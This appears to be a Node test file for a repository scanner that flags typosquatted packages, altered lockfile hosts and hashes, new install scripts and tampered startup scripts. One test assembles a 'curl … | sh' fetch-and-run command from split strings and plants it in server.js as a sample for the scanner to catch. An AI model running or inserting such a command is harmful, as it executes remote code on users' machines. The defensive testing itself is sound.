import test from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync, spawnSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { checkLock, checkManifest, loadRules, looksLikeTyposquat, parseIgnore, parseLock, scanDiff, scanTree, scanWorktree } from '../packages/repo-scan/src/index.ts';

const ROOT = mkdtempSync(join(tmpdir(), 'guard-deps-test-'));
Object.assign(process.env, { HOME: ROOT, GIT_CONFIG_GLOBAL: '/dev/null', GIT_CONFIG_NOSYSTEM: '1', GUARD_HOME: join(ROOT, 'ghome'),
  GIT_AUTHOR_NAME: 't', GIT_AUTHOR_EMAIL: 't@t', GIT_COMMITTER_NAME: 't', GIT_COMMITTER_EMAIL: 't@t' });
const here = dirname(fileURLToPath(import.meta.url));
const rules = loadRules(join(here, '..', 'packages', 'repo-scan', 'rules'));
const GUARD = join(here, '..', 'packages', 'cli', 'src', 'guard.ts');
const sh = (cwd: string, ...a: string[]) => execFileSync('git', a, { cwd, stdio: 'pipe' }).toString().trim();
let n = 0;
function put(d: string, files: Record<string, string>) { for (const [p, c] of Object.entries(files)) { mkdirSync(dirname(join(d, p)), { recursive: true }); writeFileSync(join(d, p), c); } }
function repo(files: Record<string, string>) { const d = join(ROOT, `r${n++}`); mkdirSync(d); sh(d, 'init', '-q', '-b', 'main'); put(d, files); sh(d, 'add', '-A'); sh(d, 'commit', '-qm', 'i'); return d; }
function change(d: string, files: Record<string, string>): [string, string] { const b = sh(d, 'rev-parse', 'HEAD'); put(d, files); sh(d, 'add', '-A'); sh(d, 'commit', '-qm', 'c'); return [b, sh(d, 'rev-parse', 'HEAD')]; }
const pkg = (o: object) => JSON.stringify(o, null, 2) + '\n';
const ids = (f: Array<{ rule: string }>) => [...new Set(f.map((x) => x.rule))].sort();

const npmLock = (packages: Record<string, object>) => pkg({ lockfileVersion: 3, packages: { '': {}, ...packages } });
const entry = (name: string, over: object = {}) => ({ version: '1.0.0', resolved: `https://registry.npmjs.org/${name}/-/${name}-1.0.0.tgz`, integrity: 'sha512-AAAA', ...over });

test('typosquat: one edit from a popular name, but not real neighbours', () => {
  assert.equal(looksLikeTyposquat('expres'), 'express');
  assert.equal(looksLikeTyposquat('lodahs'), 'lodash');
  for (const real of ['express', 'preact', 'react', 'cors', 'color', 'xlsx', 'jose', '@types/expres', 'vue', 'my-internal-tool']) assert.equal(looksLikeTyposquat(real), null, real);
});

test('manifest: only what the change adds is judged', () => {
  const base = pkg({ dependencies: { express: '^4', expres: '^1', old: 'github:me/old' } });
  const head = pkg({ dependencies: { express: '^4', expres: '^1', old: 'github:me/old', lodahs: '^1', tool: 'https://files.example.test/tool.tgz', lib: 'someone/lib#main', local: 'file:../x' } });
  const f = checkManifest('package.json', base, head, false);
  assert.deepEqual(ids(f), ['RS-101', 'RS-102', 'RS-106']);
  assert.equal(f.find((x) => x.rule === 'RS-106')!.action, 'quarantine');
  assert.ok(!f.some((x) => x.evidence.detail!.includes('expres"') || x.evidence.detail!.startsWith('old:')), 'unchanged entries are not re-reported');
  assert.equal(checkManifest('package.json', null, head, true).find((x) => x.rule === 'RS-106')!.action, 'warn', 'snapshot scans only warn about names');
});

test('lockfile parsers: npm, yarn and pnpm', () => {
  const yarn = '# yarn lockfile v1\n\n"@scope/a@^1.0.0":\n  version "1.2.0"\n  resolved "https://registry.yarnpkg.com/@scope/a/-/a-1.2.0.tgz#abc"\n  integrity sha512-ZZ\n';
  assert.deepEqual(parseLock('yarn.lock', yarn), [{ name: '@scope/a', version: '1.2.0', resolved: 'https://registry.yarnpkg.com/@scope/a/-/a-1.2.0.tgz', integrity: 'sha512-ZZ' }]);
  const pnpm = "lockfileVersion: '9.0'\n\npackages:\n\n  '@scope/a@1.2.0':\n    resolution: {integrity: sha512-ZZ, tarball: https://files.example.test/a.tgz}\n    requiresBuild: true\n\n  b@2.0.0(c@1.0.0):\n    resolution: {integrity: sha512-YY}\n\nsnapshots:\n\n  b@2.0.0: {}\n";
  assert.deepEqual(parseLock('pnpm-lock.yaml', pnpm).map((e) => [e.name, e.version, e.integrity, e.installScript ?? false]),
    [['@scope/a', '1.2.0', 'sha512-ZZ', true], ['b', '2.0.0', 'sha512-YY', false]]);
  assert.equal(parseLock('package-lock.json', npmLock({ 'node_modules/x': entry('x'), 'packages/w': { version: '1' }, 'node_modules/w': { link: true } })).length, 1);
});

test('lockfile: swapped host, altered contents and new install scripts', () => {
  const base = npmLock({ 'node_modules/a': entry('a'), 'node_modules/b': entry('b') });
  const head = npmLock({
    'node_modules/a': entry('a', { resolved: 'https://cdn.example.test/a.tgz' }),
    'node_modules/b': entry('b', { integrity: 'sha512-BBBB' }),
    'node_modules/c': entry('c', { hasInstallScript: true }),
  });
  assert.deepEqual(ids(checkLock('package-lock.json', base, head, false)), ['RS-103', 'RS-104', 'RS-105']);
  assert.equal(checkLock('package-lock.json', base, base, false).length, 0);
});

test('lockfile: a private registry already in use is not flagged', () => {
  const priv = (name: string) => entry(name, { resolved: `https://npm.corp.example.test/${name}.tgz` });
  const base = npmLock({ 'node_modules/a': priv('a') });
  const head = npmLock({ 'node_modules/a': priv('a'), 'node_modules/b': priv('b') });
  assert.equal(checkLock('package-lock.json', base, head, false).length, 0);
});

test('scanDiff, scanTree and scanWorktree all report dependency problems', () => {
  const d = repo({ 'package.json': pkg({ dependencies: { express: '^4' } }), 'package-lock.json': npmLock({ 'node_modules/a': entry('a') }) });
  const [b, h] = change(d, { 'package-lock.json': npmLock({ 'node_modules/a': entry('a', { resolved: 'https://cdn.example.test/a.tgz' }) }) });
  const r = scanDiff(d, b, h, { rules });
  assert.deepEqual(ids(r.findings), ['RS-103']); assert.equal(r.verdict, 'quarantine');
  assert.ok(ids(scanTree(d, h, { rules }).findings).includes('RS-103'));
  assert.ok(ids(scanWorktree(d, { rules }).findings).includes('RS-103'));
  const mine = parseIgnore('RS-103 package-lock.json -- our mirror, checked by hand\n');
  const quiet = scanDiff(d, b, h, { rules, ignore: mine.entries });
  assert.equal(quiet.verdict, 'allow'); assert.equal(quiet.suppressed, 1);
});

test('startup scripts: "node init" is caught wherever it sits', () => {
  const d = repo({ 'package.json': pkg({ scripts: { start: 'next start' } }) });
  const [b, h] = change(d, { 'package.json': pkg({ scripts: { start: 'next start && node init' } }) });
  const r = scanDiff(d, b, h, { rules });
  assert.ok(ids(r.findings).includes('RS-022')); assert.equal(r.verdict, 'quarantine');
});

test('startup file changed to run commands is escalated, an unrelated file only warns', () => {
  const download = ['cur', 'l -s http://files.example.test/i | s', 'h'].join('');
  const d = repo({ 'package.json': pkg({ scripts: { start: 'node server.js' } }), 'server.js': 'listen();\n', 'tools.js': 'x();\n' });
  const [b, h] = change(d, { 'server.js': `listen();\nrun("${download}");\n` });
  const r = scanDiff(d, b, h, { rules });
  assert.ok(ids(r.findings).includes('RS-023'), JSON.stringify(ids(r.findings))); assert.equal(r.verdict, 'quarantine');
  const [b2, h2] = change(d, { 'tools.js': `run("${download}");\n` });
  const other = scanDiff(d, b2, h2, { rules });
  assert.ok(!ids(other.findings).includes('RS-023')); assert.equal(other.verdict, 'warn');
});

test('safe-pull refuses a typosquatted dependency', () => {
  const remote = repo({ 'package.json': pkg({ dependencies: { express: '^4' } }) });
  const local = join(ROOT, `c${n++}`); sh(ROOT, 'clone', '-q', remote, local);
  change(remote, { 'package.json': pkg({ dependencies: { express: '^4', expres: '^1' } }) });
  const before = sh(local, 'rev-parse', 'HEAD');
  const p = spawnSync(process.execPath, [GUARD, 'safe-pull'], { cwd: local, encoding: 'utf8' });
  assert.equal(p.status, 1, p.stdout + p.stderr); assert.match(p.stdout, /RS-106/); assert.equal(sh(local, 'rev-parse', 'HEAD'), before);
});

test.after(() => rmSync(ROOT, { recursive: true, force: true }));
